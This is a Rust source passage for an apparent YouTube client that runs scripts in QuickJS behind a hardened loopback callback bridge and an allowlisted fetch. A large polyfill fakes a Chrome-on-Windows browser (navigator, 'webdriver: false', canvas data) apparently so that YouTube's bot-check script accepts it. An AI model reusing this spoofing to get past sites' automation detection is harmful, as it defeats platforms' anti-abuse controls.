use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::HashMap;
use std::fmt::Write as _;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering};
use std::sync::{mpsc, Arc, Mutex};
use std::time::{Duration, Instant};

const BG_USER_AGENT_FALLBACK: &str =
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";
const VISITOR_TTL: Duration = Duration::from_secs(6 * 3600);
const PLAYER_TTL: Duration = Duration::from_secs(6 * 3600);
const MAX_CALLBACK_BODY_BYTES: u64 = 2 * 1024 * 1024;
const MAX_CALLBACK_WORKERS: usize = 16;
const MAX_PLAYER_CACHE_BYTES: u64 = 16 * 1024 * 1024;

pub trait JsHost: Send + Sync {
    fn eval_async_json(&self, script_body: &str, timeout: Duration) -> Result<Value, String>;
    fn eval_sync_json(&self, expr: &str, timeout: Duration) -> Result<Value, String>;
}

pub struct CallbackBridge {
    port: u16,
    token: String,
    pending: Arc<Mutex<HashMap<String, mpsc::Sender<String>>>>,
    next_id: AtomicU64,
    shutdown_tx: Option<tokio::sync::oneshot::Sender<()>>,
    join_handle: Option<std::thread::JoinHandle<()>>,
}

fn generate_bridge_token() -> Result<String, String> {
    let mut bytes = [0u8; 32];
    getrandom::fill(&mut bytes).map_err(|e| format!("CSPRNG error: {e}"))?;
    let mut out = String::with_capacity(64);
    for b in bytes {
        let _ = write!(&mut out, "{b:02x}");
    }
    Ok(out)
}

struct WorkerSlotGuard(Arc<AtomicUsize>);

impl Drop for WorkerSlotGuard {
    fn drop(&mut self) {
        self.0.fetch_sub(1, Ordering::AcqRel);
    }
}

fn try_acquire_worker_slot(counter: &Arc<AtomicUsize>) -> Option<WorkerSlotGuard> {
    let mut cur = counter.load(Ordering::Acquire);
    loop {
        if cur >= MAX_CALLBACK_WORKERS {
            return None;
        }
        match counter.compare_exchange_weak(cur, cur + 1, Ordering::AcqRel, Ordering::Acquire) {
            Ok(_) => return Some(WorkerSlotGuard(Arc::clone(counter))),
            Err(actual) => cur = actual,
        }
    }
}

fn constant_time_eq(a: &[u8], b: &[u8]) -> bool {
    if a.len() != b.len() {
        return false;
    }
    let mut diff = 0u8;
    for (x, y) in a.iter().zip(b.iter()) {
        diff |= x ^ y;
    }
    diff == 0
}

fn bridge_cors_response(
    status: axum::http::StatusCode,
    body: impl Into<axum::body::Body>,
) -> axum::response::Response {
    axum::response::Response::builder()
        .status(status)
        .header("Access-Control-Allow-Origin", "https://www.youtube.com")
        .header("Access-Control-Allow-Methods", "POST, OPTIONS")
        .header(
            "Access-Control-Allow-Headers",
            "content-type, x-nada-cb-token",
        )
        .body(body.into())
        .expect("valid bridge response")
}

#[derive(Clone)]
struct BridgeState {
    expected_host: String,
    token: String,
    pending: Arc<Mutex<HashMap<String, mpsc::Sender<String>>>>,
    active_workers: Arc<AtomicUsize>,
}

async fn handle_bridge_request(
    axum::extract::State(state): axum::extract::State<BridgeState>,
    axum::extract::Path(req_id): axum::extract::Path<String>,
    req: axum::extract::Request,
) -> axum::response::Response {
    // Reject missing, duplicate, or non-loopback Host headers (DNS rebinding guard)
    let mut host_headers = req.headers().get_all(axum::http::header::HOST).iter();
    let host_ok = match (host_headers.next(), host_headers.next()) {
        (Some(v), None) => v
            .to_str()
            .is_ok_and(|h| h.eq_ignore_ascii_case(&state.expected_host)),
        _ => false,
    };
    if !host_ok {
        return bridge_cors_response(axum::http::StatusCode::FORBIDDEN, "forbidden");
    }

    let method = req.method().clone();
    if method == axum::http::Method::OPTIONS {
        return bridge_cors_response(axum::http::StatusCode::OK, axum::body::Body::empty());
    }
    if method != axum::http::Method::POST {
        return bridge_cors_response(
            axum::http::StatusCode::METHOD_NOT_ALLOWED,
            "method not allowed",
        );
    }

    let mut tok_headers = req.headers().get_all("x-nada-cb-token").iter();
    let authorized = match (tok_headers.next(), tok_headers.next()) {
        (Some(v), None) => match v.to_str() {
            Ok(s) => constant_time_eq(s.as_bytes(), state.token.as_bytes()),
            Err(_) => false,
        },
        _ => false,
    };
    if !authorized {
        return bridge_cors_response(axum::http::StatusCode::FORBIDDEN, "forbidden");
    }

    // Reject duplicate Content-Length headers to prevent request smuggling
    let mut cl_headers = req
        .headers()
        .get_all(axum::http::header::CONTENT_LENGTH)
        .iter();
    let content_len = match (cl_headers.next(), cl_headers.next()) {
        (None, None) => None,
        (Some(v), None) => match v.to_str().ok().and_then(|s| s.trim().parse::<u64>().ok()) {
            Some(n) => Some(n),
            None => {
                return bridge_cors_response(
                    axum::http::StatusCode::BAD_REQUEST,
                    "invalid content-length",
                );
            }
        },
        _ => {
            return bridge_cors_response(
                axum::http::StatusCode::BAD_REQUEST,
                "duplicate content-length",
            );
        }
    };

    // Acquire worker slot BEFORE draining or reading body (prevents concurrency bypass DoS)
    let Some(_slot) = try_acquire_worker_slot(&state.active_workers) else {
        return bridge_cors_response(
            axum::http::StatusCode::SERVICE_UNAVAILABLE,
            "service unavailable",
        );
    };

    if content_len.is_some_and(|len| len > MAX_CALLBACK_BODY_BYTES) {
        // On Windows Winsock, closing with unread request bytes triggers WSAECONNABORTED (10053)
        // on the sender before it can read the 413 response. Drain small over-limit bodies safely.
        if content_len.is_some_and(|len| len <= MAX_CALLBACK_BODY_BYTES * 2) {
            let _ = tokio::time::timeout(
                Duration::from_secs(5),
                axum::body::to_bytes(req.into_body(), (MAX_CALLBACK_BODY_BYTES * 2) as usize),
            )
            .await;
        }
        return bridge_cors_response(
            axum::http::StatusCode::PAYLOAD_TOO_LARGE,
            "payload too large",
        );
    }

    // Avoid buffering up to 2 MB for unknown/expired request IDs
    let has_pending = state
        .pending
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .contains_key(&req_id);
    if !has_pending {
        return bridge_cors_response(axum::http::StatusCode::OK, "ok");
    }

    let read_res = tokio::time::timeout(
        Duration::from_secs(10),
        axum::body::to_bytes(req.into_body(), MAX_CALLBACK_BODY_BYTES as usize),
    )
    .await;
    let Ok(bytes_res) = read_res else {
        return bridge_cors_response(
            axum::http::StatusCode::REQUEST_TIMEOUT,
            "request timeout",
        );
    };
    let Ok(bytes) = bytes_res else {
        return bridge_cors_response(
            axum::http::StatusCode::PAYLOAD_TOO_LARGE,
            "payload too large",
        );
    };
    let Ok(body) = String::from_utf8(bytes.to_vec()) else {
        return bridge_cors_response(axum::http::StatusCode::BAD_REQUEST, "invalid utf-8");
    };
    if let Some(tx) = state
        .pending
        .lock()
        .unwrap_or_else(|e| e.into_inner())
        .remove(&req_id)
    {
        let _ = tx.send(body);
    }
    bridge_cors_response(axum::http::StatusCode::OK, "ok")
}

impl CallbackBridge {
    pub fn start() -> Result<Self, String> {
        let std_listener =
            std::net::TcpListener::bind("127.0.0.1:0").map_err(|e| e.to_string())?;
        std_listener
            .set_nonblocking(true)
            .map_err(|e| e.to_string())?;
        let port = std_listener.local_addr().map_err(|e| e.to_string())?.port();
        let token = generate_bridge_token()?;
        let pending: Arc<Mutex<HashMap<String, mpsc::Sender<String>>>> =
            Arc::new(Mutex::new(HashMap::new()));
        let active_workers = Arc::new(AtomicUsize::new(0));
        let (shutdown_tx, shutdown_rx) = tokio::sync::oneshot::channel::<()>();

        let state = BridgeState {
            expected_host: format!("127.0.0.1:{port}"),
            token: token.clone(),
            pending: Arc::clone(&pending),
            active_workers,
        };

        let join_handle = std::thread::Builder::new()
            .name("nada-cb-bridge".to_string())
            .spawn(move || {
                let Ok(rt) = tokio::runtime::Builder::new_current_thread()
                    .enable_all()
                    .build()
                else {
                    return;
                };
                rt.block_on(async move {
                    let Ok(listener) = tokio::net::TcpListener::from_std(std_listener) else {
                        return;
                    };
                    let app = axum::Router::new()
                        .route("/_bg/{req_id}", axum::routing::any(handle_bridge_request))
                        .with_state(state);
                    let _ = axum::serve(listener, app)
                        .with_graceful_shutdown(async move {
                            let _ = shutdown_rx.await;
                        })
                        .await;
                });
            })
            .map_err(|e| e.to_string())?;

        Ok(Self {
            port,
            token,
            pending,
            next_id: AtomicU64::new(1),
            shutdown_tx: Some(shutdown_tx),
            join_handle: Some(join_handle),
        })
    }

    pub fn port(&self) -> u16 {
        self.port
    }

    pub fn token(&self) -> &str {
        &self.token
    }

    pub fn register(&self) -> (String, String, mpsc::Receiver<String>) {
        let id = self.next_id.fetch_add(1, Ordering::Relaxed).to_string();
        let (tx, rx) = mpsc::channel();
        self.pending
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .insert(id.clone(), tx);
        let url = format!("http://127.0.0.1:{}/_bg/{}", self.port, id);
        (id, url, rx)
    }

    pub fn cancel(&self, id: &str) {
        self.pending
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .remove(id);
    }
}

impl Drop for CallbackBridge {
    fn drop(&mut self) {
        if let Some(tx) = self.shutdown_tx.take() {
            let _ = tx.send(());
        }
        if let Some(handle) = self.join_handle.take() {
            let _ = handle.join();
        }
    }
}

pub fn wrap_async_script(script_body: &str, cb_url: &str, cb_token: &str) -> String {
    let cb_json = serde_json::to_string(cb_url).unwrap_or_else(|_| "\"\"".to_string());
    let tok_json = serde_json::to_string(cb_token).unwrap_or_else(|_| "\"\"".to_string());
    format!(
        r#"(async () => {{
  const __cb = {cb_json};
  const __cbToken = {tok_json};
  try {{
    const __res = await (async () => {{
{script_body}
    }})();
    await fetch(__cb, {{
      method: "POST",
      headers: {{ "content-type": "application/json", "X-Nada-Cb-Token": __cbToken }},
      body: JSON.stringify({{ ok: true, value: __res }})
    }});
  }} catch (__err) {{
    try {{
      await fetch(__cb, {{
        method: "POST",
        headers: {{ "content-type": "application/json", "X-Nada-Cb-Token": __cbToken }},
        body: JSON.stringify({{ ok: false, error: __err ? ((__err.message || String(__err)) + (__err.stack ? "\n" + __err.stack : "")) : "unknown JS error" }})
      }});
    }} catch (_) {{}}
  }}
}})();"#
    )
}

pub fn unwrap_callback_payload(raw: &str) -> Result<Value, String> {
    let parsed: Value =
        serde_json::from_str(raw).map_err(|e| format!("invalid callback json: {e}"))?;
    if parsed.get("ok").and_then(Value::as_bool) == Some(true) {
        Ok(parsed.get("value").cloned().unwrap_or(Value::Null))
    } else {
        let err = parsed
            .get("error")
            .and_then(Value::as_str)
            .unwrap_or("unknown JS error");
        Err(err.to_string())
    }
}

pub fn parse_sync_json_result(raw: &str) -> Result<Value, String> {
    if raw.is_empty() {
        return Err("empty eval_with_callback result (possible JS exception)".to_string());
    }
    let val: Value =
        serde_json::from_str(raw).map_err(|e| format!("invalid sync eval json: {e}"))?;
    if let Some(inner) = val.as_str() {
        if let Ok(parsed) = serde_json::from_str::<Value>(inner) {
            return Ok(parsed);
        }
    }
    Ok(val)
}

const QUICKJS_POLYFILLS: &str = r##"
(() => {
  const g = globalThis;
  g.window = g;
  g.self = g;
  g.top = g;
  g.parent = g;
  g.location = {
    href: "https://www.youtube.com/robots.txt",
    origin: "https://www.youtube.com",
    protocol: "https:",
    host: "www.youtube.com",
    hostname: "www.youtube.com",
    pathname: "/robots.txt",
    search: "",
    hash: "",
    toString() { return this.href; }
  };
  g.navigator = {
    userAgent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    appVersion: "5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    appName: "Netscape",
    appCodeName: "Mozilla",
    product: "Gecko",
    productSub: "20030107",
    language: "en-US",
    languages: ["en-US", "en"],
    platform: "Win32",
    vendor: "Google Inc.",
    vendorSub: "",
    onLine: true,
    hardwareConcurrency: 8,
    deviceMemory: 8,
    webdriver: false,
    maxTouchPoints: 0,
    cookieEnabled: true,
    plugins: [],
    mimeTypes: [],
    javaEnabled() { return false; }
  };
  g.screen = { width: 1920, height: 1080, availWidth: 1920, availHeight: 1040, colorDepth: 24, pixelDepth: 24 };
  g.history = { length: 1, state: null, back() {}, forward() {}, go() {}, pushState() {}, replaceState() {} };
  const makeStorage = () => {
    const m = Object.create(null);
    return {
      getItem(k) { return Object.prototype.hasOwnProperty.call(m, k) ? m[k] : null; },
      setItem(k, v) { m[String(k)] = String(v); },
      removeItem(k) { delete m[String(k)]; },
      clear() { for (const k of Object.keys(m)) delete m[k]; },
      get length() { return Object.keys(m).length; },
      key(i) { return Object.keys(m)[i] ?? null; }
    };
  };
  g.localStorage = makeStorage();
  g.sessionStorage = makeStorage();
  g.devicePixelRatio = 1;
  g.innerWidth = 1280;
  g.innerHeight = 720;
  g.outerWidth = 1280;
  g.outerHeight = 800;
  g.performance = {
    timeOrigin: Date.now(),
    now() { return Date.now() - this.timeOrigin; },
    timing: { navigationStart: Date.now() - 1000 }
  };
  function makeEl(tag) {
    const el = {
      tagName: String(tag || "DIV").toUpperCase(),
      nodeName: String(tag || "DIV").toUpperCase(),
      nodeType: 1,
      style: { setProperty() {}, getPropertyValue() { return ""; }, removeProperty() {} },
      classList: { add() {}, remove() {}, contains() { return false; }, toggle() { return false; } },
      children: [],
      childNodes: [],
      dataset: {},
      attributes: [],
      parentNode: null,
      parentElement: null,
      ownerDocument: null,
      contentWindow: null,
      contentDocument: null,
      innerHTML: "",
      textContent: "",
      width: 300,
      height: 150,
      clientWidth: 300,
      clientHeight: 150,
      offsetWidth: 300,
      offsetHeight: 150,
      getBoundingClientRect() { return { top: 0, left: 0, bottom: 150, right: 300, width: 300, height: 150, x: 0, y: 0 }; },
      appendChild(c) { if (c && typeof c === "object") { c.parentNode = this; c.parentElement = this; } this.children.push(c); this.childNodes.push(c); return c; },
      removeChild(c) { return c; },
      insertBefore(c) { if (c && typeof c === "object") { c.parentNode = this; c.parentElement = this; } this.children.push(c); this.childNodes.push(c); return c; },
      setAttribute(k, v) { this[k] = String(v); },
      getAttribute(k) { return this[k] ?? null; },
      hasAttribute(k) { return k in this; },
      removeAttribute(k) { delete this[k]; },
      addEventListener() {},
      removeEventListener() {},
      dispatchEvent() { return true; },
      getElementsByTagName() { return []; },
      querySelector() { return null; },
      querySelectorAll() { return []; },
      cloneNode() { return makeEl(tag); },
      getContext() {
        return {
          canvas: null,
          fillStyle: "#000",
          strokeStyle: "#000",
          font: "10px sans-serif",
          textBaseline: "alphabetic",
          globalCompositeOperation: "source-over",
          fillRect() {}, clearRect() {}, strokeRect() {},
          getImageData() { return { data: new Uint8ClampedArray(16), width: 2, height: 2 }; },
          putImageData() {}, fillText() {}, strokeText() {},
          measureText() { return { width: 10 }; },
          beginPath() {}, arc() {}, moveTo() {}, lineTo() {}, rect() {}, fill() {}, stroke() {}, closePath() {},
          save() {}, restore() {}, translate() {}, rotate() {}, scale() {}, transform() {}, setTransform() {},
          isPointInPath() { return false; }
        };
      },
      toDataURL() { return "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="; }
    };
    if (el.tagName === "IFRAME") {
      el.contentWindow = g;
      el.contentDocument = g.document;
    }
    return el;
  }
  const docEl = makeEl("html");
  const headEl = makeEl("head");
  const bodyEl = makeEl("body");
  g.document = {
    nodeType: 9,
    nodeName: "#document",
    readyState: "complete",
    compatMode: "CSS1Compat",
    characterSet: "UTF-8",
    charset: "UTF-8",
    contentType: "text/html",
    URL: g.location.href,
    documentURI: g.location.href,
    domain: "www.youtube.com",
    referrer: "",
    cookie: "",
    title: "",
    hidden: false,
    visibilityState: "visible",
    defaultView: g,
    location: g.location,
    documentElement: docEl,
    head: headEl,
    body: bodyEl,
    activeElement: bodyEl,
    currentScript: null,
    scripts: [],
    images: [],
    forms: [],
    links: [],
    styleSheets: [],
    hasFocus() { return true; },
    createElement(t) { const el = makeEl(t); el.ownerDocument = g.document; return el; },
    createElementNS(_ns, t) { const el = makeEl(t); el.ownerDocument = g.document; return el; },
    createTextNode(t) { return { nodeType: 3, nodeName: "#text", textContent: String(t), ownerDocument: g.document }; },
    createDocumentFragment() { return makeEl("fragment"); },
    createEvent() { return { initEvent() {} }; },
    getElementById() { return null; },
    getElementsByTagName(t) {
      const u = String(t || "").toLowerCase();
      if (u === "head") return [headEl];
      if (u === "body") return [bodyEl];
      if (u === "html") return [docEl];
      return [];
    },
    getElementsByClassName() { return []; },
    querySelector(s) {
      if (s === "head") return headEl;
      if (s === "body") return bodyEl;
      if (s === "html") return docEl;
      return null;
    },
    querySelectorAll() { return []; },
    addEventListener() {},
    removeEventListener() {},
    dispatchEvent() { return true; }
  };
  docEl.ownerDocument = g.document;
  headEl.ownerDocument = g.document;
  bodyEl.ownerDocument = g.document;
  g.EventTarget = function EventTarget() {};
  g.Window = function Window() {};
  g.Document = function Document() {};
  g.HTMLDocument = function HTMLDocument() {};
  g.Element = function Element() {};
  g.HTMLElement = function HTMLElement() {};
  g.HTMLCanvasElement = function HTMLCanvasElement() {};
  g.HTMLIFrameElement = function HTMLIFrameElement() {};
  g.Node = function Node() {};
  g.Event = function Event(t) { this.type = t; };
  g.CustomEvent = function CustomEvent(t, o) { this.type = t; this.detail = o && o.detail; };
  g.MutationObserver = function MutationObserver() { this.observe = () => {}; this.disconnect = () => {}; };
  g.XMLHttpRequest = function XMLHttpRequest() {};
  g.MessageChannel = class MessageChannel {
    constructor() {
      const ch = this;
      this.port1 = {
        onmessage: null,
        postMessage(data) {
          Promise.resolve().then(() => {
            if (typeof ch.port2.onmessage === "function") ch.port2.onmessage({ data });
          });
        },
        start() {}, close() {}
      };
      this.port2 = {
        onmessage: null,
        postMessage(data) {
          Promise.resolve().then(() => {
            if (typeof ch.port1.onmessage === "function") ch.port1.onmessage({ data });
          });
        },
        start() {}, close() {}
      };
    }
  };
  g.URLSearchParams = class URLSearchParams {
    constructor(init) {
      this._p = [];
      if (typeof init === "string") {
        const s = init.startsWith("?") ? init.slice(1) : init;
        for (const part of s.split("&")) {
          if (!part) continue;
          const idx = part.indexOf("=");
          if (idx < 0) this._p.push([decodeURIComponent(part.replace(/\+/g, " ")), ""]);
          else this._p.push([decodeURIComponent(part.slice(0, idx).replace(/\+/g, " ")), decodeURIComponent(part.slice(idx + 1).replace(/\+/g, " "))]);
        }
      }
    }
    get(k) { const f = this._p.find(x => x[0] === k); return f ? f[1] : null; }
    set(k, v) { this.delete(k); this._p.push([String(k), String(v)]); }
    append(k, v) { this._p.push([String(k), String(v)]); }
    delete(k) { this._p = this._p.filter(x => x[0] !== k); }
    has(k) { return this._p.some(x => x[0] === k); }
    toString() { return this._p.map(([k, v]) => encodeURIComponent(k) + "=" + encodeURIComponent(v)).join("&"); }
    forEach(cb) { for (const [k, v] of this._p) cb(v, k, this); }
  };
  g.URL = class URL {
    constructor(url, base) {
      let s = String(url);
      if (base && !/^[a-zA-Z][a-zA-Z0-9+.-]*:/.test(s)) {
        const b = String(base);
        const m = b.match(/^([a-zA-Z]+:\/\/[^/?#]+)/);
        if (m) s = s.startsWith("/") ? m[1] + s : m[1] + "/" + s;
      }
      const m = s.match(/^([a-zA-Z]+:)\/\/([^/?#]*)([^?#]*)(\?[^#]*)?(#.*)?$/);
      if (!m) throw new TypeError("Invalid URL: " + s);
      this.protocol = m[1];
      this.host = m[2];
      const hp = this.host.split(":");
      this.hostname = hp[0];
      this.port = hp[1] || "";
      this.origin = this.protocol + "//" + this.host;
      this.pathname = m[3] || "/";
      this.search = m[4] || "";
      this.hash = m[5] || "";
      this.searchParams = new g.URLSearchParams(this.search);
    }
    get href() {
      const sp = this.searchParams.toString();
      return this.origin + this.pathname + (sp ? "?" + sp : "") + this.hash;
    }
    toString() { return this.href; }
  };
  g.addEventListener = function () {};
  g.removeEventListener = function () {};
  g.postMessage = function () {};
  g.getComputedStyle = function () { return { getPropertyValue() { return ""; } }; };
  g.matchMedia = function () { return { matches: false, addListener() {}, removeListener() {} }; };
  g.__nada_errs = [];
  g.setTimeout = function (fn, _delay, ...args) {
    if (typeof fn === "function") Promise.resolve().then(() => { try { fn(...args); } catch (e) { g.__nada_errs.push("setTimeout: " + (e && e.message ? e.message : String(e))); } });
    return 1;
  };
  g.clearTimeout = function () {};
  g.setInterval = function () { return 1; };
  g.clearInterval = function () {};
  g.requestAnimationFrame = function (fn) {
    if (typeof fn === "function") Promise.resolve().then(() => { try { fn(g.performance.now()); } catch (e) { g.__nada_errs.push("rAF: " + (e && e.message ? e.message : String(e))); } });
    return 1;
  };
  g.cancelAnimationFrame = function () {};

  const B64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
  g.btoa = function btoa(str) {
    const s = String(str);
    let out = "";
    for (let i = 0; i < s.length; i += 3) {
      const c1 = s.charCodeAt(i) & 0xff;
      const h2 = i + 1 < s.length;
      const h3 = i + 2 < s.length;
      const c2 = h2 ? (s.charCodeAt(i + 1) & 0xff) : 0;
      const c3 = h3 ? (s.charCodeAt(i + 2) & 0xff) : 0;
      const n = (c1 << 16) | (c2 << 8) | c3;
      out += B64[(n >> 18) & 63] + B64[(n >> 12) & 63] + (h2 ? B64[(n >> 6) & 63] : "=") + (h3 ? B64[n & 63] : "=");
    }
    return out;
  };
  g.atob = function atob(input) {
    let s = String(input).replace(/[\t\n\f\r ]+/g, "");
    if (s.length % 4 === 1) throw new Error("Invalid base64");
    let out = "";
    let bc = 0, bs = 0;
    for (let i = 0; i < s.length; i++) {
      const ch = s.charAt(i);
      if (ch === "=") break;
      const idx = B64.indexOf(ch);
      if (idx < 0) continue;
      bs = bc % 4 ? bs * 64 + idx : idx;
      if (bc++ % 4) out += String.fromCharCode(255 & (bs >> ((-2 * bc) & 6)));
    }
    return out;
  };

  g.TextEncoder = class TextEncoder {
    encode(str = "") {
      const s = String(str);
      const bytes = [];
      for (let i = 0; i < s.length; i++) {
        let code = s.charCodeAt(i);
        if (code < 0x80) {
          bytes.push(code);
        } else if (code < 0x800) {
          bytes.push(0xc0 | (code >> 6), 0x80 | (code & 0x3f));
        } else if (code >= 0xd800 && code <= 0xdbff && i + 1 < s.length) {
          const low = s.charCodeAt(++i);
          const cp = ((code - 0xd800) << 10) + (low - 0xdc00) + 0x10000;
          bytes.push(0xf0 | (cp >> 18), 0x80 | ((cp >> 12) & 0x3f), 0x80 | ((cp >> 6) & 0x3f), 0x80 | (cp & 0x3f));
        } else {
          bytes.push(0xe0 | (code >> 12), 0x80 | ((code >> 6) & 0x3f), 0x80 | (code & 0x3f));
        }
      }
      return new Uint8Array(bytes);
    }
  };

  g.TextDecoder = class TextDecoder {
    decode(input) {
      if (!input) return "";
      const bytes = input instanceof Uint8Array ? input : new Uint8Array(input.buffer || input);
      let out = "";
      let i = 0;
      while (i < bytes.length) {
        const b1 = bytes[i++];
        if (b1 < 0x80) {
          out += String.fromCharCode(b1);
        } else if ((b1 & 0xe0) === 0xc0) {
          const b2 = bytes[i++] & 0x3f;
          out += String.fromCharCode(((b1 & 0x1f) << 6) | b2);
        } else if ((b1 & 0xf0) === 0xe0) {
          const b2 = bytes[i++] & 0x3f;
          const b3 = bytes[i++] & 0x3f;
          out += String.fromCharCode(((b1 & 0x0f) << 12) | (b2 << 6) | b3);
        } else {
          const b2 = bytes[i++] & 0x3f;
          const b3 = bytes[i++] & 0x3f;
          const b4 = bytes[i++] & 0x3f;
          const cp = (((b1 & 0x07) << 18) | (b2 << 12) | (b3 << 6) | b4) - 0x10000;
          out += String.fromCharCode(0xd800 + (cp >> 10), 0xdc00 + (cp & 0x3ff));
        }
      }
      return out;
    }
  };

  if (!g.crypto) {
    g.crypto = {
      getRandomValues(arr) {
        if (!arr || typeof arr.byteLength !== "number" || !arr.buffer) {
          throw new TypeError("Expected TypedArray");
        }
        if (arr.byteLength > 65536) {
          throw new RangeError("QuotaExceededError: max 65536 bytes");
        }
        if (arr.byteLength === 0) return arr;
        const rnd = g.__nada_random_bytes(arr.byteLength);
        const view = new Uint8Array(arr.buffer, arr.byteOffset || 0, arr.byteLength);
        for (let i = 0; i < view.length; i++) view[i] = rnd[i];
        return arr;
      }
    };
  }

  g.fetch = async function fetch(url, init) {
    const reqObj = {
      url: String(url),
      method: (init && init.method) ? String(init.method) : "GET",
      headers: (init && init.headers) ? init.headers : {},
      body: (init && init.body != null) ? String(init.body) : null
    };
    const rawResp = g.__nada_native_fetch(JSON.stringify(reqObj));
    const parsed = JSON.parse(rawResp);
    if (!parsed.ok_transport) {
      throw new Error(parsed.error || "fetch transport error");
    }
    const status = parsed.status || 200;
    const textBody = parsed.body || "";
    return {
      ok: status >= 200 && status < 300,
      status,
      url: String(url),
      async text() { return textBody; },
      async json() { return JSON.parse(textBody); }
    };
  };
})();
"##;

enum QjsCmd {
    EvalAsync(String, Duration, mpsc::Sender<Result<Value, String>>),
    EvalSync(String, Duration, mpsc::Sender<Result<Value, String>>),
}

pub struct QuickJsHost {
    tx: mpsc::Sender<QjsCmd>,
}

fn is_allowed_native_fetch_url(url: &str, bridge_port: u16) -> bool {
    let Ok(parsed) = reqwest::Url::parse(url) else {
        return false;
    };
    if !parsed.username().is_empty() || parsed.password().is_some() {
        return false;
    }
    match parsed.scheme() {
        "http" => {
            parsed.host_str() == Some("127.0.0.1")
                && parsed.port() == Some(bridge_port)
                && parsed.path().starts_with("/_bg/")
        }
        "https" => {
            let Some(host) = parsed.host_str() else {
                return false;
            };
            let host = host.trim_end_matches('.');
            if host.is_empty() || host.starts_with('[') || host.parse::<std::net::IpAddr>().is_ok()
            {
                return false;
            }
            const ALLOWED_DOMAINS: [&str; 4] = [
                "youtube.com",
                "googlevideo.com",
                "gstatic.com",
                "google.com",
            ];
            ALLOWED_DOMAINS.iter().any(|domain| {
                host.eq_ignore_ascii_case(domain)
                    || (host.len() > domain.len()
                        && host[host.len() - domain.len()..].eq_ignore_ascii_case(domain)
                        && host.as_bytes()[host.len() - domain.len() - 1] == b'.')
            })
        }
        _ => false,
    }
}

fn execute_native_fetch(
    client: &reqwest::blocking::Client,
    bridge_port: u16,
    req_json: String,
) -> String {
    let parsed: Value = match serde_json::from_str(&req_json) {
        Ok(v) => v,
        Err(e) => {
            return serde_json::json!({
                "ok_transport": false,
                "error": format!("invalid fetch req json: {e}")
            })
            .to_string();
        }
    };
    let url = parsed.get("url").and_then(Value::as_str).unwrap_or("");
    if !is_allowed_native_fetch_url(url, bridge_port) {
        return serde_json::json!({
            "ok_transport": false,
            "error": format!("blocked fetch URL: {url}")
        })
        .to_string();
    }
    let method = parsed
        .get("method")
        .and_then(Value::as_str)
        .unwrap_or("GET");
    let mut builder = match method.to_ascii_uppercase().as_str() {
        "POST" => client.post(url),
        "HEAD" => client.head(url),
        "OPTIONS" => client.request(reqwest::Method::OPTIONS, url),
        _ => client.get(url),
    };
    builder = builder
        .header(reqwest::header::USER_AGENT, BG_USER_AGENT_FALLBACK)
        .header(reqwest::header::ORIGIN, "https://www.youtube.com")
        .header(reqwest::header::REFERER, "https://www.youtube.com/");

    if let Some(hdrs) = parsed.get("headers").and_then(Value::as_object) {
        for (k, v) in hdrs {
            if let Some(vs) = v.as_str() {
                builder = builder.header(k.as_str(), vs);
            }
        }
    }
    if let Some(body) = parsed.get("body").and_then(Value::as_str) {
        builder = builder.body(body.to_string());
    }

    match builder.send() {
        Ok(resp) => {
            let status = resp.status().as_u16();
            let body = resp.text().unwrap_or_default();
            serde_json::json!({
                "ok_transport": true,
                "status": status,
                "body": body
            })
            .to_string()
        }
        Err(e) => serde_json::json!({
            "ok_transport": false,
            "error": e.to_string()
        })
        .to_string(),
    }
}

impl QuickJsHost {
    pub fn start() -> Result<Self, String> {
        let (tx, rx) = mpsc::channel::<QjsCmd>();
        let (init_tx, init_rx) = mpsc::channel::<Result<(), String>>();

        std::thread::Builder::new()
            .name("nada-qjs-host".to_string())
            .stack_size(8 * 1024 * 1024)
            .spawn(move || {
                let bridge = match CallbackBridge::start() {
                    Ok(b) => b,
                    Err(e) => {
                        let _ = init_tx.send(Err(e));
                        return;
                    }
                };
                let bridge_port = bridge.port();
                let http = match reqwest::blocking::Client::builder()
                    .connect_timeout(Duration::from_secs(10))
                    .timeout(Duration::from_secs(20))
                    .redirect(reqwest::redirect::Policy::custom(move |attempt| {
                        if attempt.previous().len() >= 5 {
                            attempt.stop()
                        } else {
                            let prev_is_https = attempt
                                .previous()
                                .last()
                                .is_some_and(|u| u.scheme() == "https");
                            if (prev_is_https && attempt.url().scheme() != "https")
                                || !is_allowed_native_fetch_url(attempt.url().as_str(), bridge_port)
                            {
                                attempt.error("blocked redirect URL")
                            } else {
                                attempt.follow()
                            }
                        }
                    }))
                    .build()
                {
                    Ok(c) => c,
                    Err(e) => {
                        let _ = init_tx.send(Err(e.to_string()));
                        return;
                    }
                };
                let rt = match rquickjs::Runtime::new() {
                    Ok(r) => r,
                    Err(e) => {
                        let _ = init_tx.send(Err(format!("QuickJS runtime init failed: {e}")));
                        return;
                    }
                };
                rt.set_max_stack_size(4 * 1024 * 1024);
                rt.set_memory_limit(64 * 1024 * 1024);
                let qjs_epoch = Instant::now();
                let js_deadline_ms = Arc::new(AtomicU64::new(0));
                let js_deadline_cb = Arc::clone(&js_deadline_ms);
                rt.set_interrupt_handler(Some(Box::new(move || {
                    let dl = js_deadline_cb.load(Ordering::Relaxed);
                    dl != 0 && qjs_epoch.elapsed().as_millis() as u64 >= dl
                })));
                let ctx = match rquickjs::Context::full(&rt) {
                    Ok(c) => c,
                    Err(e) => {
                        let _ = init_tx.send(Err(format!("QuickJS context init failed: {e}")));
                        return;
                    }
                };

                let poly_res: Result<(), String> = ctx.with(|ctx| {
                    let http_cl = http.clone();
                    let fetch_fn = rquickjs::Function::new(ctx.clone(), move |req_json: String| {
